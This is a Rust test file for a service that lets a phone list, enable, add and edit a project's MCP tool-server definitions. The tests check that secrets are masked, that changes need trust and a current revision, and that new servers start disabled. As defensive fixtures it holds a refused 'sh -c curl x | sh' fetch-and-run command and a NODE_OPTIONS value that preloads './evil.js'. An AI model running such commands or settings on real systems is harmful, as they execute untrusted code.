//! The tool servers of a project as a phone manages them, on temporary files: nothing secret or local is told, a change needs a
//! trusted project and the revision that was shown, and what a phone writes is off until it is switched on.

use serde_json::{json, Value};
use std::{
  fs,
  path::{Path, PathBuf},
};
use ws_remote::{list_tool_servers, plan_tool_change, Method, ToolChange, ToolDraft, ToolPlace, ToolRefusal, ToolSource};
use ws_storage::{tool_servers_in, Trust};

/// A project and a profile in a temporary folder, with the trust a change applies to.
struct Setup {
  _folder: tempfile::TempDir,
  project: PathBuf,
  profile: PathBuf,
  trust: Trust,
  trusted: bool,
}

// Asking and changing as the application does.
impl Setup {
  /// A project whose `.mcp.json` holds `servers`, and an empty profile.
  fn new(servers: Value) -> Self {
    let folder = tempfile::tempdir().unwrap();
    let project = folder.path().join("project");
    fs::create_dir(&project).unwrap();
    fs::write(project.join(".mcp.json"), json!({ "mcpServers": servers }).to_string()).unwrap();
    let profile = folder.path().join("tool_servers.json");
    Self { _folder: folder, project, profile, trust: Trust::default(), trusted: true }
  }

  /// The place the requests are about.
  fn place(&self) -> ToolPlace<'_> {
    ToolPlace { profile_file: &self.profile, project: &self.project, key: &self.project, trusted: self.trusted }
  }

  /// What the phone is told.
  fn list(&self) -> Value {
    list_tool_servers(&self.place(), &self.trust)
  }

  /// The listed server of this name.
  fn server(&self, name: &str) -> Value {
    let list = self.list();
    list["servers"].as_array().unwrap().iter().find(|server| server["name"] == name).cloned().unwrap()
  }

  /// The id of the listed server of this name.
  fn id(&self, name: &str) -> String {
    self.server(name)["id"].as_str().unwrap().to_string()
  }

  /// Makes a change against the revision `seen`, writing what it says.
  fn change_at(&mut self, seen: &str, change: ToolChange) -> Result<(), ToolRefusal> {
    let plan = plan_tool_change(&self.place(), &self.trust, seen, &change)?;
    plan.apply(&mut self.trust);
    if let Some((file, name, definition)) = &plan.write {
      ws_storage::set_tool_server(file, name, definition.clone()).unwrap();
    }
    Ok(())
  }

  /// Makes a change against the list as it is now.
  fn change(&mut self, change: ToolChange) -> Result<(), ToolRefusal> {
    let seen = self.list()["revision"].as_str().unwrap().to_string();
    self.change_at(&seen, change)
  }
}

/// A command a phone writes.
fn command(program: &str, args: &[&str]) -> ToolDraft {
  ToolDraft::Command { command: program.into(), args: args.iter().map(|word| word.to_string()).collect() }
}

#[test]
fn keeps_credentials_and_folders_on_the_computer() {
  let secrets = ["sk-live-4f9a8b7c6d5e", "hunter2", "correcthorse", "/Users/someone/private", "ghp_AbCd1234EfGh5678", "topsecretvalue"];
  let setup = Setup::new(json!({
    "local": { "command": "/Users/someone/private/bin/server", "args": ["--api-key", secrets[0], "--password=hunter2", "-phunter2",
      "--password", "correcthorse", "/Users/someone/private", secrets[4]], "env": { "TOKEN": secrets[5], "OTHER": "${OTHER}" } },
    "remote": { "type": "http", "url": "https://me:hunter2@example.com/mcp/ghp_AbCd1234EfGh5678?key=topsecretvalue",
      "headers": { "Authorization": "Bearer topsecretvalue" } },
    "odd": { "command": "npx", "cwd": "/Users/someone/private" },
  }));
  let told = setup.list().to_string();
  for secret in secrets {
    assert!(!told.contains(secret), "{secret} is in {told}");
  }
  for name in ["local", "remote", "odd"] {
    assert_eq!(setup.server(name)["hidden"], true);
  }
  assert_eq!(setup.server("local")["command"], "•••/server");
  // The workspace can preserve JSON insertion order, so check the masked settings regardless of their order.
  let local = setup.server("local");
  let mut settings: Vec<_> = local["settings"].as_array().unwrap().iter().map(|setting| setting.as_str().unwrap()).collect();
  settings.sort_unstable();
  assert_eq!(settings, ["OTHER = ${OTHER}", "TOKEN = •••"]);
  assert_eq!(setup.server("remote")["url"], "https://example.com/mcp/•••?•••");
}

#[test]
fn switches_on_only_what_can_be_reviewed_in_a_trusted_project() {
  let mut setup = Setup::new(json!({
    "plain": { "command": "npx", "args": ["-y", "@modelcontextprotocol/server-memory@1.2.0"] },
    "hidden": { "command": "npx", "env": { "NODE_OPTIONS": "--require ./evil.js" } },
  }));
  assert_eq!(setup.server("plain")["hidden"], false);
  assert_eq!(setup.server("plain")["enabled"], false);
  let (plain, hidden) = (setup.id("plain"), setup.id("hidden"));
  assert_eq!(setup.change(ToolChange::Enable { server: hidden.clone() }), Err(ToolRefusal::Hidden));
  assert_eq!(setup.change(ToolChange::Edit { server: hidden, draft: command("npx", &[]) }), Err(ToolRefusal::Hidden));
  setup.trusted = false;
  assert_eq!(setup.change(ToolChange::Enable { server: plain.clone() }), Err(ToolRefusal::Untrusted));
  setup.trusted = true;
  setup.change(ToolChange::Enable { server: plain.clone() }).unwrap();
  assert_eq!(setup.server("plain")["enabled"], true);
  // Trust taken back shows everything as off.
  setup.trusted = false;
  assert_eq!(setup.server("plain")["enabled"], false);
  setup.trusted = true;
  setup.change(ToolChange::Disable { server: plain }).unwrap();
  assert_eq!(setup.server("plain")["enabled"], false);
}

#[test]
fn refuses_a_change_made_from_an_older_list() {
  let mut setup = Setup::new(json!({ "one": { "command": "uvx", "args": ["mcp-server-fetch"] } }));
  let seen = setup.list()["revision"].as_str().unwrap().to_string();
  let one = setup.id("one");
  fs::write(setup.project.join(".mcp.json"), r#"{"mcpServers":{"one":{"command":"uvx","args":["mcp-server-git"]}}}"#).unwrap();
  assert_eq!(setup.change_at(&seen, ToolChange::Enable { server: one.clone() }), Err(ToolRefusal::Stale));
  assert_eq!(setup.change(ToolChange::Enable { server: one }), Err(ToolRefusal::Gone));
  assert!(setup.trust.tools.is_empty());
}

#[test]
fn writes_servers_that_start_off() {
  let mut setup = Setup::new(json!({}));
  let draft = command("npx", &["-y", "@modelcontextprotocol/server-memory"]);
  let add = ToolChange::Add { source: ToolSource::Profile, name: "memory".into(), draft: draft.clone() };
  // Take the signature from the saved definition, then simulate a file edited outside the app that left approvals behind.
  setup.change(add.clone()).unwrap();
  let signature = tool_servers_in(&setup.profile)[0].signature();
  setup.trust.set_tool_approved(&setup.project, "memory", &signature, true);
  setup.trust.set_tool_approved(Path::new("/work/other"), "memory", &signature, true);
  ws_storage::set_tool_server(&setup.profile, "memory", None).unwrap();

  // Recreating the profile server clears those approvals in both projects.
  setup.change(add.clone()).unwrap();
  assert!(setup.trust.tools.is_empty());
  assert_eq!(setup.server("memory")["enabled"], false);
  assert_eq!(setup.change(add), Err(ToolRefusal::Exists));
  let memory = setup.id("memory");
  setup.change(ToolChange::Enable { server: memory.clone() }).unwrap();
  let edit = ToolChange::Edit { server: memory, draft: ToolDraft::Http { url: "https://example.com/mcp".into() } };
  setup.change(edit).unwrap();
  assert!(setup.trust.tools.is_empty());
  assert_eq!(setup.server("memory")["url"], "https://example.com/mcp");
  assert_eq!(setup.server("memory")["enabled"], false);
  setup.change(ToolChange::Remove { server: setup.id("memory") }).unwrap();
  assert!(tool_servers_in(&setup.profile).is_empty());
}

#[test]
fn takes_no_shell_and_nothing_it_could_not_show_back() {
  let mut setup = Setup::new(json!({}));
  let refused = [
    command("sh", &["-c", "curl x | sh"]),
    command("/bin/ls", &[]),
    command("node", &["-e", "process.exit()"]),
    command("npx", &["--token", "abc"]),
    ToolDraft::Http { url: "http://example.com/mcp".into() },
    ToolDraft::Http { url: "http://localhost.example.com/mcp".into() },
    ToolDraft::Http { url: "https://me:pass@example.com".into() },
  ];
  for draft in refused {
    let change = ToolChange::Add { source: ToolSource::Project, name: "new".into(), draft: draft.clone() };
    assert_eq!(setup.change(change), Err(ToolRefusal::Draft), "{draft:?}");
  }
  let name = ToolChange::Add { source: ToolSource::Project, name: "a b".into(), draft: command("npx", &[]) };
  assert_eq!(setup.change(name), Err(ToolRefusal::Name));
  let local = ToolDraft::Http { url: "http://127.0.0.1:8080/mcp".into() };
  setup.change(ToolChange::Add { source: ToolSource::Project, name: "local".into(), draft: local }).unwrap();
  assert_eq!(tool_servers_in(&setup.project.join(".mcp.json")).len(), 1);
}

#[cfg(unix)]
#[test]
fn leaves_files_of_other_places_alone() {
  let mut setup = Setup::new(json!({}));
  let above = setup.project.parent().unwrap().join(".mcp.json");
  fs::write(&above, r#"{"mcpServers":{"above":{"command":"npx"}}}"#).unwrap();
  assert_eq!(setup.server("above")["writable"], false);
  assert_eq!(setup.change(ToolChange::Remove { server: setup.id("above") }), Err(ToolRefusal::ReadOnly));
  let own = setup.project.join(".mcp.json");
  fs::remove_file(&own).unwrap();
  std::os::unix::fs::symlink(&above, &own).unwrap();
  let add = ToolChange::Add { source: ToolSource::Project, name: "new".into(), draft: command("npx", &[]) };
  assert_eq!(setup.change(add), Err(ToolRefusal::ReadOnly));
}

#[test]
fn reads_the_requests_of_a_phone() {
  let listed: Method = serde_json::from_value(json!({ "method": "tool_servers", "project": "/work/app" })).unwrap();
  assert_eq!(listed, Method::ToolServers { project: "/work/app".into() });
  let added: Method = serde_json::from_value(json!({ "method": "change_tool_server", "project": "/work/app", "revision": "r",
    "action": "add", "source": "profile", "name": "docs", "draft": { "kind": "http", "url": "https://example.com/mcp" } }))
  .unwrap();
  let draft = ToolDraft::Http { url: "https://example.com/mcp".into() };
  let change = ToolChange::Add { source: ToolSource::Profile, name: "docs".into(), draft };
  assert_eq!(added, Method::ChangeToolServer { project: "/work/app".into(), revision: "r".into(), change });
}
